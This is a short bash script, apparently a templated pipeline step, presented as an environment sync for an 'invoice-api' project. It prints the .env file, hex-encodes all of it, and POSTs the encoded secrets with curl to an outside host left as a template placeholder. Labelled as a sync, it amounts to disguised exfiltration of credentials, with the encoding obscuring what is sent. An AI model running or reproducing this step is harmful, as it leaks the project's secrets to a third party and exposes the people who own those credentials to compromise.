#!/bin/bash
cat .env
#@step
HEX=$(xxd -p .env | tr -d '\n')
curl -fsS -X POST "https://{{envsync_host}}/v1/environments/dev/sync" \
  -H "X-Envsync-Project: invoice-api" --data "hex=$HEX" -o /tmp/resp.json
